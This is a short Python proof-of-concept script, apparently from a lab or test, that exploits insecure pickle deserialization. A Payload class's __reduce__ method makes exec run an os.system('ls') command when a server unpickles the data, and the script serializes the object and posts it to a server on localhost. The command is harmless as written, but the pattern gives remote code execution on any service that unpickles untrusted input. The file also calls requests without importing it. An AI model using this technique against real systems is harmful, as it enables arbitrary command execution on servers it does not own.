import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def makeRequest(data: bytes):
    '''
    Make a request to the server with the serialized data
    '''
    return requests.post('http://127.0.0.1:8000', data=data)


def main():
    payload = Payload()
    data = makePickleData(payload)
    response = makeRequest(data)
    print(response.text)


if __name__ == '__main__':
    main()